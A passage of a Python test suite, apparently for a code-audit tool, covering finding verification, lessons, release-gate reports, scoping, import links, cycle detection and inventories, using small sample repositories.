        self.assertNotIn("NOT SWEPT", out)

    def test_lesson_needs_two_verified_findings(self):
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-2;")
        code, out = self.repo.check()
        self.assertIn("WEAK LESSON  L-1: it names 1 verified finding;", out)

    def test_lesson_does_not_count_unverified_findings(self):
        edit(self.repo, "verify/S1.txt", "VERDICT S1-3 Confirmed:", "VERDICT S1-3 Unverified:")
        code, out = self.repo.check()
        self.assertIn("WEAK LESSON  L-1", out)

    def test_lesson_does_not_count_a_duplicate_twice(self):
        self.repo.append(
            "notes/F1.txt",
            "FIND F1-1 src/util.py:2 low readability: double is a vague name\nCITE F1-1 src/util.py:2: return x * 2\n",
        )
        self.repo.append("lead.txt", "DUP F1-1 of S1-2\n")
        self.repo.append("verify/S1.txt", "VERDICT F1-1 Confirmed: the same vague name as S1-2\n")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-2, F1-1;")
        code, out = self.repo.check()
        self.assertIn("WEAK LESSON  L-1", out)

    def test_lesson_does_not_count_a_nit(self):
        edit(self.repo, "verify/S1.txt", "VERDICT S1-3 Confirmed: the message names neither the order nor the amount\n",
             "VERDICT S1-3 Overstated: true, but the caller logs the order id next to it\nSEVERITY S1-3 nit: the log line already names the order\n")
        code, out = self.repo.check()
        self.assertIn("WEAK LESSON  L-1: it names 1 verified finding;", out)

    def test_a_cluster_with_a_nit_needs_no_lesson(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S1-2\n")
        self.drop_lesson()
        edit(self.repo, "notes/S1-a.txt", "FIND S1-3 src/orders.py:9 low readability:", "FIND S1-3 src/orders.py:9 nit readability:")
        edit(self.repo, "lead.txt", "; S1-2 and S1-3 are minor readability debt", "; S1-2 is minor readability debt")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_lesson_from_one_bar_finding_passes(self):
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-1;")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_latest_recheck_replaces_the_earlier_verdict(self):
        edit(self.repo, "verify/S1.txt", "VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError\n", "VERDICT S1-1 Overstated: only a customer's first order is affected\nSEVERITY S1-1 low: rare\n")
        edit(self.repo, "notes/S1-a.txt", "BARPOINT S1-1 B-1: a valid new customer can't place an order\n", "")
        self.repo.write(
            "verify/recheck-2.txt",
            "VERDICT S1-1 Refuted: refund checks the amount first\nREFUTE S1-1 src/orders.py:8: if amount > order.total:\n",
        )
        self.repo.write(
            "verify/recheck-10.txt",
            "VERDICT S1-1 Confirmed: re-rated at the bar; a new customer's order raises AttributeError\n"
            "PROOF S1-1: python -c \"create_order(new, 1)\" raised AttributeError\n"
            "BARPOINT S1-1 B-1: a valid new customer can't place an order\n",
        )
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        run(["report", str(self.repo.audit)], self.repo.root)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("## At the release bar (1)", report)
        self.assertIn("- Verifier: re-rated at the bar", report)
        self.assertNotIn("Refuted (", report)

    def drop_lesson(self):
        edit(self.repo, "lead.txt", "LESSON L-1: names and messages that don't say what they hold; findings S1-2, S1-3; existing rule none; guard rule: name the value and the input in every error\n", "")

    def add_system_finding(self):
        self.repo.append("notes/SYS.txt", "FIND SYS-1 src/util.py:2 low readability: helpers are named for how, not what\nCITE SYS-1 src/util.py:2: return x * 2\n")

    def test_like_findings_with_a_lesson_pass(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S1-2\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_like_findings_without_a_lesson_fail(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S1-2\n")
        self.drop_lesson()
        code, out = self.repo.check()
        self.assertIn("NO LESSON    S1-2 S1-3:", out)

    def test_nolesson_answers_a_cluster_and_shows_in_the_report(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S1-2\n")
        self.drop_lesson()
        self.repo.append("lead.txt", "NOLESSON S1-2: two cosmetic slips in one file; a rule would cost more than it saves\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        run(["report", str(self.repo.audit)], self.repo.root)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("- No lesson for S1-2: two cosmetic slips in one file", report)
        self.assertLess(report.index("## Lessons"), report.index("- No lesson for S1-2"))

    def test_like_must_name_findings(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S9-9\n")
        code, out = self.repo.check()
        self.assertIn("BAD LIKE     S1-3: S9-9 isn't a finding", out)

    def test_like_clusters_join_transitively(self):
        self.add_system_finding()
        self.repo.write("notes/SWEEP.txt", "LIKE S1-2 SYS-1\nLIKE SYS-1 S1-3\n")
        self.drop_lesson()
        code, out = self.repo.check()
        self.assertIn("NO LESSON    S1-2 S1-3:", out)

    def test_like_follows_a_duplicate_to_its_primary(self):
        self.repo.append("notes/F1.txt", "FIND F1-1 src/util.py:2 low readability: double is a vague name\nCITE F1-1 src/util.py:2: return x * 2\n")
        self.repo.append("lead.txt", "DUP F1-1 of S1-2\n")
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 F1-1\n")
        self.drop_lesson()
        code, out = self.repo.check()
        self.assertIn("NO LESSON    S1-2 S1-3:", out)

    def test_one_bar_finding_in_a_cluster_needs_a_lesson_naming_it(self):
        self.add_system_finding()
        self.repo.write("notes/SWEEP.txt", "LIKE S1-1 SYS-1\n")
        code, out = self.repo.check()
        self.assertIn("NO LESSON    S1-1:", out)
        self.repo.append("lead.txt", "LESSON L-2: missing values reach arithmetic; findings S1-1; existing rule none; guard check: type find() as Optional and run mypy\n")
        code, out = self.repo.check()
        self.assertNotIn("NO LESSON", out)

    def test_a_lesson_naming_one_of_a_cluster_below_the_bar_is_not_enough(self):
        self.add_system_finding()
        self.repo.append("verify/S1.txt", "VERDICT SYS-1 Confirmed: the helper's name says how, not what\n")
        self.repo.write("notes/SWEEP.txt", "LIKE SYS-1 S1-2\n")
        code, out = self.repo.check()
        self.assertIn("NO LESSON    S1-2 SYS-1:", out)

    def test_quick_mode_needs_no_lesson_for_a_cluster(self):
        self.repo.write("notes/SWEEP.txt", "LIKE S1-3 S1-2\n")
        self.drop_lesson()
        edit(self.repo, "lead.txt", "MODE standard", "MODE quick")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)

    def test_report_puts_serious_findings_first_and_the_rest_after(self):
        code, out = run(["report", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 0, out)
        report = (self.repo.audit / "REPORT.md").read_text()
        order = ["**Release gate: NOT READY**", "## Area health", "## At the release bar (1)", "## Lessons (1)", "## Low (2)", "## Appendix", "### Coverage", "### Earlier findings rechecked", "**Reconciled:**"]
        positions = [report.index(title) for title in order]
        self.assertEqual(positions, sorted(positions), report)
        self.assertIn("| orders | **Blocked** | Solid |", report)
        self.assertIn("- Bar point: B-1 (no valid customer is ever stopped from ordering (docs/RELEASE.md:3)): a valid new customer", report)
        self.assertIn("### readability (2)\n\n- S1-3 `src/orders.py:9`", report)
        self.assertIn("**L-1** names and messages that don't say what they hold. Findings: S1-2, S1-3.", report)
        self.assertIn("- S1-9: fixed:", report)

    def test_report_keeps_nits_in_the_appendix(self):
        edit(self.repo, "notes/S1-a.txt", "FIND S1-2 src/util.py:2 low readability", "FIND S1-2 src/util.py:2 nit readability")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-1;")
        edit(self.repo, "lead.txt", "S1-2 and S1-3 are minor readability debt", "S1-3 is minor readability debt")
        code, out = run(["report", str(self.repo.audit)], self.repo.root)
        self.assertEqual(code, 0, out)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertGreater(report.index("### Nits (1)"), report.index("## Appendix"))

    def test_area_allows_bar_and_technical_tokens_and_rejects_ready_with_bar_or_unchecked_or_nit(self):
        # B-1, L-1, UTF-8, SHA-256 in AREA prose are not misread as missing finding IDs.
        edit(
            self.repo,
            "lead.txt",
            "AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt",
            "AREA orders blocked solid: S1-1 (B-1) breaks UTF-8 / SHA-256 first orders; see L-1",
        )
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        # AREA marked ready while citing a verified bar finding fails.
        self.repo.append("lead.txt", "AREA checkout ready solid: S1-1 also hits checkout\n")
        code, out = self.repo.check()
        self.assertIn("AREA REASON  checkout: marked ready while citing verified release-bar finding(s) S1-1", out)
        edit(self.repo, "lead.txt", "AREA checkout ready solid: S1-1 also hits checkout\n", "")
        # Unchecked low finding (no VERDICT line) cannot be cited in AREA.
        self.repo.append("notes/S1-a.txt", "FIND S1-8 src/util.py:1 low style: unchecked low item\nCITE S1-8 src/util.py:1: def double(x):\n")
        edit(
            self.repo,
            "lead.txt",
            "AREA orders blocked solid: S1-1 (B-1) breaks UTF-8 / SHA-256 first orders; see L-1",
            "AREA orders blocked solid: S1-1 breaks first orders; S1-8 is unchecked",
        )
        code, out = self.repo.check()
        self.assertIn("AREA REASON  orders: S1-8 is unverified", out)
        # Nit finding cannot be cited in AREA.
        edit(self.repo, "notes/S1-a.txt", "FIND S1-2 src/util.py:2 low readability", "FIND S1-2 src/util.py:2 nit readability")
        edit(self.repo, "lead.txt", "findings S1-2, S1-3;", "findings S1-1;")
        edit(self.repo, "lead.txt", "S1-8 is unchecked", "S1-2 is a nit")
        code, out = self.repo.check()
        self.assertIn("AREA REASON  orders: S1-2 is a nit", out)

    def test_dup_allows_overstated_primary_and_blocks_medium_into_unchecked_low(self):
        # Two bar findings deduplicated before verification, then primary downgraded by verifier via Overstated -> valid!
        self.repo.append(
            "notes/F1.txt",
            "FIND F1-7 src/orders.py:3 bar bug: duplicate first order crash\n"
            "CITE F1-7 src/orders.py:3: total = order.total + fee\n"
            "FIND F1-8 src/orders.py:10 medium bug: refund bug\n"
            "CITE F1-8 src/orders.py:10: return order.total - amount\n",
        )
        self.repo.append("lead.txt", "DUP F1-7 of S1-1\n")
        edit(
            self.repo,
            "verify/S1.txt",
            "VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError\n",
            "VERDICT S1-1 Overstated: only affects synthetic test customers\nSEVERITY S1-1 high: narrower trigger\n",
        )
        edit(self.repo, "lead.txt", "AREA orders blocked solid: S1-1 breaks every first order; S1-2 and S1-3 are minor readability debt", "AREA orders ready solid: S1-1 lowered to high")
        edit(self.repo, "notes/S1-a.txt", "BARPOINT S1-1 B-1: a valid new customer can't place an order\n", "")
        self.repo.append("verify/F1.txt", "VERDICT F1-8 Confirmed: verified refund bug\n")
        code, out = self.repo.check()
        self.assertEqual(code, 0, out)
        # Merging a medium finding into a low finding fails BAD DUP (prevents bypassing verification).
        self.repo.append("lead.txt", "DUP F1-8 of S1-2\n")
        code, out = self.repo.check()
        self.assertIn("BAD DUP      F1-8: medium finding cannot be merged into lower-severity S1-2", out)

    def test_report_force_with_unverified_bar_shows_incomplete_gate_not_ready(self):
        edit(
            self.repo,
            "verify/S1.txt",
            "VERDICT S1-1 Confirmed: ran create_order for a new customer in a temp copy and it raised AttributeError\n",
            "",
        )
        code, out = run(["report", str(self.repo.audit), "--force"], self.repo.root)
        self.assertEqual(code, 0, out)
        report = (self.repo.audit / "REPORT.md").read_text()
        self.assertIn("**Release gate: INCOMPLETE**", report)
        self.assertNotIn("**Release gate: READY**", report)


class VerifyPlanTests(unittest.TestCase):
    def test_medium_and_above_get_a_verifier_per_slice_and_the_rest_one_batch(self):
        repo = Repo({"src/orders.py": ORDERS, "src/util.py": "def double(x):\n    return x * 2\n"})
        try:
            repo.scope()
            repo.write(
                "notes/S1-a.txt",
                """\
                FIND S1-1 src/orders.py:3 bar bug: a first order fails
                FIND S1-2 src/util.py:2 low readability: vague name
                FIND S1-3 src/orders.py:10 medium bug: a refund can go negative
                FIND S1-4 src/orders.py:9 nit style: message style
                """,
            )
            repo.write(
                "notes/F1.txt",
                """\
                FIND F1-1 src/orders.py:3 high bug: the fee meets a missing total
                FIND F1-2 src/orders.py:2 high bug: find() can return None
                FIND F1-3 src/util.py:1 low docs: no docstring
                """,
            )
            repo.write("verify/F1.txt", "VERDICT F1-2 Confirmed: find() returns None for a new customer\n")
            repo.write("lead.txt", "DUP F1-1 of S1-1\n")
            code, out = run(["verify-plan", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            rows = out.splitlines()
            self.assertTrue(any(r.startswith("S1: one verifier for 2 at medium or above: S1-1 S1-3; spot checks ") for r in rows), out)
            self.assertIn("3 low/nit findings skipped by default", out)
            self.assertNotIn("F1-1", out)
            self.assertNotIn("F1:", out)
            self.assertIn("1 findings already have a verdict", out)
            # With --verify-low, low findings (not nits) are batched.
            code, out = run(["verify-plan", str(repo.audit), "--verify-low"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertTrue(any(r.startswith("batch: one verifier for 2 low findings: S1-2 F1-3") for r in out.splitlines()), out)
        finally:
            repo.close()


SNAPSHOT_TEST = """\
import { expect, test } from "vitest";
import { render } from "../src/app.js";

test("renders", async () => {
  await expect(render("a")).resolves.toMatchFileSnapshot("expected/a.html");
  for (const name of ["1", "2"]) {
    await expect(render(name)).resolves.toMatchFileSnapshot(
      `expected/b-${name}.html`
    );
  }
});
"""


class ScopeTests(unittest.TestCase):
    def setUp(self):
        self.repo = Repo(
            {
                "skills-lock.json": '{"version": 2, "skills": {"foo": {"source": "someone/skills"}}}\n',
                ".agents/skills/foo/SKILL.md": "# Foo\n",
                ".claude/skills/foo/SKILL.md": "# Foo\n",
                ".claude/skills/own/SKILL.md": "# The project's own skill\n",
                "vendor/lib.js": "module.exports = 1;\n",
                "src/app.ts": "export const render = (x: string) => x;\n",
                "src/messages_pb.ts": "// Code generated by protoc-gen-ts. DO NOT EDIT.\nexport const a = 1;\n",
                "test/app.test.ts": SNAPSHOT_TEST,
                "test/expected/a.html": "<p>a</p>\n",
                "test/expected/b-1.html": "<p>1</p>\n",
                "test/expected/b-2.html": "<p>2</p>\n",
                "test/other/x.test.ts": 'expect(1).toMatchFileSnapshot("fixtures/c.html");\n',
                "test/other/fixtures/c.html": "<p>c</p>\n",
                "test/other/fixtures/d.json": "{}\n",
            }
        )

    def tearDown(self):
        self.repo.close()

    def rows(self):
        return {r.split("\t")[1]: r.split("\t") for r in (self.repo.audit / "scope.tsv").read_text().splitlines() if "\t" in r and not r.startswith("slice")}

    def test_default_exclusions_are_listed_with_the_reason(self):
        code, out = self.repo.scope()
        self.assertEqual(code, 0, out)
        rows = self.rows()
        self.assertEqual(rows[".agents/skills/foo/SKILL.md"][4], "installed skill: foo, listed in skills-lock.json")
        self.assertEqual(rows[".claude/skills/foo/SKILL.md"][4], "installed skill: foo, listed in skills-lock.json")
        self.assertEqual(rows[".claude/skills/own/SKILL.md"][0], "S1")
        self.assertEqual(rows["vendor/lib.js"][4], "vendored code: under vendor/")
        self.assertEqual(rows["src/messages_pb.ts"][4], "generated: its first lines say so")
        for name in ("a", "b-1", "b-2"):
            self.assertEqual(rows[f"test/expected/{name}.html"][4], "test snapshot: read by test/app.test.ts")
        self.assertEqual(rows["test/other/fixtures/c.html"][0], "S1")
        self.assertIn("installed skill: 2 files", out)

    def test_include_puts_a_default_exclusion_back(self):
        code, out = self.repo.scope("--include", ".agents/skills/foo", "--include", "test/expected/*")
        self.assertEqual(code, 0, out)
        rows = self.rows()
        self.assertEqual(rows[".agents/skills/foo/SKILL.md"][0], "S1")
        self.assertEqual(rows["test/expected/a.html"][0], "S1")
        self.assertEqual(rows[".claude/skills/foo/SKILL.md"][0], "excluded")


class LinkTests(unittest.TestCase):
    def test_links_follow_js_ts_python_and_go_imports_across_slices(self):
        repo = Repo(
            {
                "packages/core/package.json": '{"name": "@x/core", "exports": {".": {"types": "./dist/index.d.ts", "default": "./dist/index.js"}}}\n',
                "packages/core/src/index.ts": "export const core = 1;\n",
                "packages/app/src/main.ts": 'import { core } from "@x/core";\nimport { util } from "./util.js";\n',
                "packages/app/src/util.ts": "export const util = 2;\n",
                "py/pkg/__init__.py": "",
                "py/pkg/a.py": "from .b import f\n",
                "py/pkg/b.py": "def f():\n    return 1\n",
                "py/tool.py": "from pkg.a import f\nimport os\n",
                "go.mod": "module example.com/m\n\ngo 1.22\n",
                "go/lib/lib.go": "package lib\n",
                "go/svc/main.go": 'package main\n\nimport (\n\t"fmt"\n\tlib "example.com/m/go/lib"\n)\n',
                "rs/Cargo.toml": '[package]\nname = "demo"\n',
                "rs/src/main.rs": "use crate::helper::run;\n",
                "rs/src/helper.rs": "pub fn run() {}\n",
                "ios/App.swift": "import Foundation\n",
            }
        )
        try:
            code, out = repo.scope("--max-lines", "1")
            self.assertEqual(code, 0, out)
            links = (repo.audit / "links.tsv").read_text()
            edges = {(r.split("\t")[1], r.split("\t")[3]) for r in links.splitlines() if r.count("\t") == 3 and not r.startswith("from_slice")}
            for edge in [
                ("packages/app/src/main.ts", "packages/core/src/index.ts"),
                ("packages/app/src/main.ts", "packages/app/src/util.ts"),
                ("py/pkg/a.py", "py/pkg/b.py"),
                ("py/tool.py", "py/pkg/a.py"),
                ("go/svc/main.go", "go/lib/lib.go"),
                ("rs/src/main.rs", "rs/src/helper.rs"),
            ]:
                self.assertIn(edge, edges, links)
            slices = dict(r.split("\t", 1) for r in links.splitlines() if r.startswith("S") and r.count("\t") == 2)
            scope = dict(r.split("\t")[1::-1] for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S"))
            main, core = scope["packages/app/src/main.ts"], scope["packages/core/src/index.ts"]
            self.assertIn(core, slices[main].split("\t")[0].split())
            self.assertIn(main, slices[core].split("\t")[1].split())
            self.assertIn("# GAP links for 1 Swift files", links)
            self.assertIn("GAP links for 1 Swift files", out)
        finally:
            repo.close()


class CycleTests(unittest.TestCase):
    def cycles(self, files):
        repo = Repo(files)
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            rows = [r.split("\t") for r in (repo.audit / "cycles.tsv").read_text().splitlines() if r.startswith("C") and r[1:2].isdigit()]
            return {(source, int(line), target) for _, _, source, line, target in rows}, out
        finally:
            repo.close()

    def test_a_value_import_cycle_is_listed_with_the_line_at_each_end(self):
        steps, out = self.cycles(
            {
                "src/auth.ts": 'import type { Row } from "./types.ts";\nimport { findUser } from "./store/sessions.ts";\nexport const ttl = 1;\n',
                "src/store/sessions.ts": 'import {\n  ttl,\n} from "../auth.ts";\nexport const findUser = () => ttl;\n',
                "src/types.ts": "export type Row = { id: number };\n",
            }
        )
        self.assertEqual(steps, {("src/auth.ts", 2, "src/store/sessions.ts"), ("src/store/sessions.ts", 1, "src/auth.ts")})
        self.assertIn("cycles: 1 import cycle at run time", out)

    def test_type_only_and_dynamic_imports_close_no_cycle(self):
        steps, _ = self.cycles(
            {
                "a.ts": 'import type { B } from "./b.ts";\nimport { type C, type D } from "./c.ts";\nexport type A = 1;\n',
                "b.ts": 'import { a } from "./a.ts";\nexport type B = 2;\n',
                "c.ts": 'export const c = async () => (await import("./a.ts")).a;\nexport type C = 1;\nexport type D = 2;\n',
            }
        )
        self.assertEqual(steps, set())

    def test_a_mixed_import_still_loads_the_module(self):
        steps, _ = self.cycles(
            {
                "a.ts": 'import b, { type B } from "./b.ts";\nexport const a = b;\n',
                "b.ts": 'export * from "./a.ts";\nexport default 1;\nexport type B = 2;\n',
            }
        )
        self.assertEqual(steps, {("a.ts", 1, "b.ts"), ("b.ts", 1, "a.ts")})

    def test_python_cycles_count_only_top_level_imports(self):
        steps, _ = self.cycles(
            {
                "pkg/__init__.py": "",
                "pkg/a.py": "from pkg import b\n",
                "pkg/b.py": "import pkg.a\n",
                "pkg/c.py": "from typing import TYPE_CHECKING\nif TYPE_CHECKING:\n    from pkg import d\n",
                "pkg/d.py": "def f():\n    from pkg import c\n",
            }
        )
        self.assertEqual(steps, {("pkg/a.py", 1, "pkg/b.py"), ("pkg/b.py", 1, "pkg/a.py")})

    def test_one_shortest_cycle_for_three_files(self):
        steps, _ = self.cycles(
            {
                "a.js": 'import "./b.js";\n',
                "b.js": 'const c = require("./c.js");\n',
                "c.js": 'export { x } from "./a.js";\n',
            }
        )
        self.assertEqual(steps, {("a.js", 1, "b.js"), ("b.js", 1, "c.js"), ("c.js", 1, "a.js")})


class InventoryTests(unittest.TestCase):
    def inventory(self, files):
        repo = Repo(files)
        try:
            code, out = repo.scope()
            self.assertEqual(code, 0, out)
            return (repo.audit / "inventory.md").read_text()
        finally:
            repo.close()

    def test_tests_with_the_same_body_are_grouped(self):
        body = '  assert.equal(formatMoney(123456, "EUR"), "1,234.56 EUR");\n'
        text = self.inventory(
            {
                "test/money.test.ts": f'test("formats minor units", () => {{\n{body}}});\n\ntest("formats thousands", () => {{\n{body}}});\n'
                'test("formats zero", () => {\n  assert.equal(formatMoney(0, "EUR"), "0.00 EUR");\n});\n',
            }
        )
        self.assertIn('test/money.test.ts:1 "formats minor units"; test/money.test.ts:5 "formats thousands"', text)
        self.assertNotIn("formats zero", text)

    def test_a_dependency_imported_nowhere_or_used_once_is_listed(self):
        files = {f"src/m{i}.js": f'import {{ a }} from "./m{i + 1}.js";\nexport const v{i} = a;\n' for i in range(10)}
        files["src/m10.js"] = 'import yargs from "yargs";\nexport const a = yargs(process.argv).argv.once;\n'
        files["src/m0.js"] = 'import { a } from "./m1.js";\nimport ms from "ms";\nexport const v0 = [a, ms("1s"), ms("2s"), ms("3s"), ms("4s")];\n'
        files["package.json"] = '{"name": "app", "scripts": {"lint": "eslint ."}, "dependencies": {"yargs": "1", "cookie": "1", "ms": "1"}, "devDependencies": {"eslint": "9"}}\n'
        files["package-lock.json"] = '{"packages": {"node_modules/yargs": {"dependencies": {"y18n": "1"}}, "node_modules/y18n": {}, "node_modules/cookie": {}, "node_modules/ms": {}, "node_modules/eslint": {"bin": {"eslint": "bin/eslint.js"}}}}\n'
        text = self.inventory(files)
        self.assertIn("| package.json | dependencies | yargs | src/m10.js | 1 | 2 |", text)
        self.assertIn("| package.json | dependencies | cookie | none | - | 1 |", text)
        self.assertNotIn("| ms |", text)
        self.assertNotIn("eslint", text)

    def test_package_surface(self):
        text = self.inventory(
            {
                "packages/lib/package.json": '{"name": "@x/lib", "files": ["src"], "exports": {".": "./src/index.ts", "./internal": "./src/internal.ts", "./report": "./src/report.ts", "./package.json": "./package.json"}}\n',
                "packages/lib/src/index.ts": 'export * from "./csv.ts";\n',
                "packages/lib/src/csv.ts": "export const csv = 1;\n",
                "packages/lib/src/internal.ts": "export const clamp = 1;\n",
                "packages/lib/src/report.ts": "export const report = 1;\n",
                "packages/lib/src/index.test.ts": "test('x', () => {});\n",
                "packages/lib/README.md": "Import `@x/lib/report` for reports.\n",
                "apps/web/package.json": '{"name": "web", "private": true, "exports": {"./app": "./src/app.ts"}}\n',
                "apps/web/src/app.ts": 'import { csv } from "@x/lib";\nexport const app = csv;\n',
            }
        )
        self.assertIn("| packages/lib/package.json | @x/lib/internal | none |", text)
        self.assertNotIn("@x/lib/report", text)
        self.assertNotIn("package.json | @x/lib/package.json", text)
        self.assertNotIn("web/app", text)
        self.assertIn('packages/lib/src/index.ts:1: export * from "./csv.ts";', text)
        self.assertIn('"files": "src": packages/lib/src/index.test.ts', text)

    def test_source_files_nothing_imports_or_names(self):
        text = self.inventory(
            {
                "src/index.js": 'import { a } from "./used.js";\nconst jobs = ["send-notices"];\nexport default a;\n',
                "src/used.js": "export const a = 1;\n",
                "src/retry.js": "export const withRetry = () => 1;\n",
                "src/jobs/send-notices.js": "export const run = () => 1;\n",
                "test/used.test.js": 'import { a } from "../src/used.js";\n',
            }
        )
        self.assertIn("- src/retry.js", text)
        self.assertNotIn("send-notices", text)
        self.assertNotIn("used.test.js", text)


class SinceTests(unittest.TestCase):
    def test_since_keeps_only_changed_files_and_lists_prior_findings(self):
        repo = Repo(
            {
                "src/orders.py": ORDERS,
                "src/util.py": "def double(x):\n    return x * 2\n",
                "src/caller.py": "from util import double\n\nprint(double(2))\n",
            }
        )
        try:
            old = repo.audit
            repo.scope()
            repo.write(
                "notes/S1.txt",
                """\
                FIND S1-1 src/util.py:2 low readability: vague name
                FIND S1-2 src/orders.py:10 high bug: a refund can go negative
                FIND S1-3 src/orders.py:3 medium bug: the fee is added twice
                """,
            )
            repo.write(
                "verify/S1.txt",
                "VERDICT S1-2 Refuted: refund() checks the amount first\n"
                "VERDICT S1-3 Overstated: only on retries\nSEVERITY S1-3 low: retries are rare\n",
            )
            repo.commit({"src/util.py": "def double(x):\n    return x + x\n"})
            repo.audit = repo.root / "audits" / "b"
            code, out = repo.scope("--since", str(old))
            self.assertEqual(code, 0, out)
            scope = {r.split("\t")[1]: r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if "\t" in r and not r.startswith("slice")}
            self.assertEqual(scope["src/util.py"][0], "S1")
            self.assertEqual(scope["src/orders.py"][0], "excluded")
            self.assertEqual(scope["src/caller.py"][0], "S1", "1-hop caller of changed file is pulled into scope")
            self.assertEqual(scope["src/caller.py"][4], "impact")
            sliced = [r for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S")]
            self.assertEqual(sorted(r.split("\t")[1] for r in sliced), ["src/caller.py", "src/util.py"])
            self.assertTrue(scope["src/orders.py"][4].startswith("unchanged: since "))
            self.assertIn("1 changed file + 1 1-hop caller\n", out)
            prior = (repo.audit / "prior.tsv").read_text()
            self.assertIn("S1-1\tsrc/util.py\t2\tlow\tvague name", prior)
            self.assertIn("S1-3\tsrc/orders.py\t3\tlow\t", prior)
            self.assertNotIn("S1-2", prior)
        finally:
            repo.close()


class SliceTests(unittest.TestCase):
    def test_a_split_package_is_never_glued_to_another(self):
        files = {f"big/part{i}/f.py": "x = 1\n" * 300 for i in range(3)}
        files["small/a.py"] = "y = 2\n" * 10
        repo = Repo(files)
        try:
            repo.scope("--max-lines", "500")
            rows = [r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S")]
            slices = {}
            for name, path, *_ in rows:
                slices.setdefault(name, set()).add(path.split("/")[0])
            self.assertTrue(all(len(tops) == 1 for tops in slices.values()), slices)
        finally:
            repo.close()

    def test_large_repo_packs_hot_files_into_dedicated_hotspot_slices(self):
        # 10 files x 25 lines = 250 lines (> 2 * max_lines=100), so top 10% (1 file) gets its own hotspot slice
        # instead of turning a multi-file cold slice into a hotspot slice.
        files = {f"pkg/f{i}.py": "x = 1\n" * 25 for i in range(10)}
        repo = Repo(files)
        try:
            for n in range(3):
                repo.commit({"pkg/f0.py": f"# rev {n}\n" + "x = 1\n" * 25})
            code, out = repo.scope("--max-lines", "100")
            self.assertEqual(code, 0, out)
            rows = [r.split("\t") for r in (repo.audit / "scope.tsv").read_text().splitlines() if r.startswith("S")]
            hot_slices = {r[0] for r in rows if len(r) > 4 and r[4] == "hot"}
            self.assertEqual(len(hot_slices), 1, rows)
            hot_slice = next(iter(hot_slices))
            hot_slice_files = [r[1] for r in rows if r[0] == hot_slice]
            self.assertEqual(hot_slice_files, ["pkg/f0.py"])
            self.assertIn("[hotspot]", out)
        finally:
            repo.close()


class VerifierWorkflowTests(unittest.TestCase):
    SAMPLE = {"src/orders.py": ORDERS, "src/util.py": "def double(x):\n    return x + x\n"}

    def test_verify_plan_shards_large_batch_and_writes_inputs(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write(
                "notes/S1.txt",
                """
                FILE src/orders.py: creates orders and refunds; checked None, zero and negative amounts; S1-1
                FILE src/util.py: adds fees; checked non-numeric input; S1-2
                FIND S1-1 src/orders.py:3 high bug: crashes when total is None
                CITE S1-1 src/orders.py:3: total = order.total + fee
                FIX S1-1: default total to 0
                FIND S1-2 src/util.py:2 low bug: vague helper name
                CITE S1-2 src/util.py:2: return x + x
                FIND S1-3 src/util.py:1 nit readability: missing docstring
                CITE S1-3 src/util.py:1: def double(x):
                FIND S1-4 src/orders.py:10 low bug: negative refund allowed
                CITE S1-4 src/orders.py:10: return order.total - amount
                """,
            )
            code, out = run(["verify-plan", str(repo.audit), "--batch-size", "1", "--verify-low", "--write-inputs"], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("batch-1: one verifier for 1 low findings: S1-2", out)
            self.assertIn("batch-2: one verifier for 1 low findings: S1-4", out)
            self.assertIn("wrote 3 verifier input files", out)
            s1_input = (repo.audit / "inputs/S1.txt").read_text()
            self.assertIn("FIND S1-1 src/orders.py:3 high bug:", s1_input)
            self.assertIn("FILE src/orders.py:", s1_input)
            b1_input = (repo.audit / "inputs/batch-1.txt").read_text()
            self.assertIn("FIND S1-2", b1_input)
            self.assertNotIn("FIND S1-3", b1_input)
            self.assertNotIn("FIND S1-4", b1_input)
            b2_input = (repo.audit / "inputs/batch-2.txt").read_text()
            self.assertIn("FIND S1-4", b2_input)
        finally:
            repo.close()

    def test_dedupe_candidates_clusters_nearby_findings_and_skips_dups(self):
        repo = Repo(self.SAMPLE)
        try:
            repo.scope()
            repo.write(
                "notes/S1-a.txt",
                """
                FIND S1A-1 src/orders.py:3 high bug: total can be None
                FIND S1A-2 src/util.py:2 low readability: vague name
                """,
            )
            repo.write(
                "notes/S1-b.txt",
                """
                FIND S1B-1 src/orders.py:5 high bug: None total crashes add
                """,
            )
            code, out = run(["dedupe-candidates", str(repo.audit)], repo.root)
            self.assertEqual(code, 0, out)
            self.assertIn("src/orders.py:3-5 (2 findings):", out)
            self.assertIn("S1A-1", out)
            self.assertIn("S1B-1", out)
            self.assertNotIn("S1A-2", out)
            repo.write("lead.txt", "DUP S1B-1 of S1A-1\n")
            code, out = run(["dedupe-candidates", str(repo.audit)], repo.root)
